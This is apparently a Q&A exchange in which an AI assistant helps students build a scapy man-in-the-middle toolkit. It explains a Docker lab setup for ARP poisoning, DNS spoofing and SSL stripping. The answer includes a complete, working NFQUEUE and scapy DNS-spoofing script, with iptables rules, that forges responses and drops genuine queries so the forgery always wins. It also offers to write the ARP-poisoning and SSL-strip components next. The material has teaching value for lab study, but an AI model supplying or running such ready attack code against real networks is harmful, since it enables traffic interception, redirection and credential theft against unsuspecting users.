**Question**

We're building a small MITM toolkit in Python with scapy: ARP poisoning, DNS spoofing, and SSL strip. We did the ARP poisoning lab before so we know the basic idea, but this is our first time writing the tool ourselves.

Questions:

1. Test setup. We were thinking of a few Docker containers on one network (attacker, victim, server). Does that work for these attacks, or should we use real VMs instead? And how do we get the victim to generate traffic to attack (DNS lookups and HTTP requests) so there is something to intercept? How should we set it up?

2. DNS spoofing. We know the victim takes the first answer that matches its query, so we have to get ours in before the real one. But we are already in the middle, so the real answer also passes through us. In practice, how do we make sure our fake answer wins without breaking the victim's other traffic?

**Claude**

Good project — ARP/DNS/SSL-strip in a self-contained lab is a classic way to actually understand L2/L3 trust assumptions rather than just reading about them. I'll keep everything scoped to your own attacker/victim/server lab, which is what you've described. Here's the practical side of your two questions.

### 1. Test setup

**Docker works for all three, with a couple of caveats. VMs are more faithful.** For iterating on code, Docker on a single user-defined bridge network is faster and perfectly adequate for ARP poisoning, DNS spoofing, and SSL strip. Three containers (attacker, victim, server) on one user-defined bridge share an L2 segment, so ARP spoofing between them behaves the way you expect.

Caveats that will bite you if you don't know them:

- **Capabilities.** Scapy needs raw sockets. Run the attacker with `--cap-add=NET_ADMIN --cap-add=NET_RAW` (or just `--privileged` for a throwaway lab). You'll also want `iptables` inside the attacker container for the NFQUEUE approach below.
- **IP forwarding** is a namespaced sysctl, so set it per-container: `--sysctl net.ipv4.ip_forward=1` on the attacker (or `sysctl -w` inside it). This is what keeps the victim's traffic flowing through you so you stay transparent.
- **The big gotcha: Docker's embedded DNS.** User-defined bridge networks run an embedded resolver at `127.0.0.11`, and container name resolution goes there — *it never crosses the wire*, so you can't intercept it. For DNS spoofing you must point the victim at a network-reachable resolver. Run `dnsmasq` (or bind) on your server container and set the victim's `/etc/resolv.conf` to the server's IP. Now the query travels over the LAN and through your ARP-poisoned path.

Use **VMs** (VirtualBox/VMware with a host-only or "internal" network) when you want a more realistic full stack — real NICs, separate kernels, no embedded-DNS quirk — or when you want to test real browsers. If Docker networking starts fighting you, that's the signal to switch.

**Generating victim traffic.** Give the server container a trivial web server (`python3 -m http.server 80`, or nginx) and the DNS resolver, then loop on the victim:

```bash
# DNS + HTTP traffic every couple seconds
while true; do
  dig +short target.lab @10.0.0.2 >/dev/null   # 10.0.0.2 = server/resolver
  curl -s http://target.lab/ >/dev/null
  sleep 2
done
```

Two things worth designing in from the start:

- For a **real DNS race to observe**, you need the real resolver actually answering, which the dnsmasq-on-server setup gives you. Otherwise you're "winning" against nothing.
- For **SSL strip**, the victim must *start* on `http://` (type a bare domain or hit an http link) so there's a plaintext request to downgrade. Also note modern browsers refuse the downgrade for any HSTS/preloaded domain — so in a lab, test with `curl` or with a browser against a domain that isn't HSTS-preloaded, or you'll think your strip is broken when it's actually the client protecting itself. Use a made-up `.lab` domain to sidestep preload entirely.

### 2. DNS spoofing — winning the race cleanly

The reliable answer is counterintuitive: **don't race — remove the competitor.** You're already on-path, so instead of forwarding the victim's query and hoping your forged reply arrives first, you withhold the real query for your target domains so no genuine answer is ever generated. Then yours is the only matching response and it wins every time. Everything else you pass through untouched, which is what keeps the victim's other traffic healthy.

The clean way to do that selectively is `iptables` NFQUEUE + `netfilterqueue` + scapy. Queue forwarded DNS, inspect each query, hijack only the targets, accept the rest:

```bash
sysctl -w net.ipv4.ip_forward=1
iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 1
```

```python
from netfilterqueue import NetfilterQueue
from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

TARGETS = {b"target.lab.": "10.0.0.66"}   # qname -> spoofed A record

def handle(pkt):
    data = IP(pkt.get_payload())
    if data.haslayer(DNSQR):
        qname = data[DNSQR].qname
        if qname in TARGETS:
            spoof = (IP(src=data[IP].dst, dst=data[IP].src) /
                     UDP(sport=data[UDP].dport, dport=data[UDP].sport) /
                     DNS(id=data[DNS].id, qr=1, aa=1, rd=1, ra=1,
                         qd=data[DNS].qd,
                         an=DNSRR(rrname=qname, ttl=60, rdata=TARGETS[qname])))
            send(spoof, verbose=0)
            pkt.drop()          # withhold the real query -> nothing to race
            return
    pkt.accept()                # all non-target traffic passes untouched

nfq = NetfilterQueue()
nfq.bind(1, handle)
try:
    nfq.run()
except KeyboardInterrupt:
    nfq.unbind()
```

The details that make it correct and non-disruptive:

- **Copy the transaction ID, don't guess it.** On-path you can read it straight off the query (`data[DNS].id`). Blind txn-ID guessing is the *off-path* problem (Kaminsky-style); it doesn't apply to you. The victim accepts the first response matching txn ID, question, and the right src/dst IP+port — so you must **source your reply from the resolver's IP** (`src=data[IP].dst`), set `sport=53`, and reflect the victim's ephemeral port and the original question section. The snippet does this by reflecting the packet.
- **`pkt.accept()` on everything else** is the line that keeps other traffic working. Combined with `ip_forward=1`, all the victim's non-target DNS and all non-DNS traffic flows normally to the gateway/server while you're MITM. You only ever touch the exact qnames in `TARGETS`.
- **Keep the TTL modest** (e.g. 60s) so the victim caches your answer for the test but you can re-poison, and so a stale forged record doesn't linger after you stop.

If you *want* to see the unreliable pure-race for teaching purposes, swap `pkt.drop()` for `pkt.accept()` and still `send()` your spoof — you'll usually win because you're one hop away and respond immediately, but the victim will occasionally get the real answer. That's exactly why "withhold the real query" is the approach that actually answers "how do we make sure ours wins."

One ordering note: this all assumes ARP poisoning has already put you on-path and your forwarding is up, otherwise the DNS queries never reach your FORWARD chain.

If it would help, I can sketch the ARP-poisoning piece (including the restore-on-exit step so you don't leave the victim's cache broken) or the SSL-strip request-rewriting loop next.
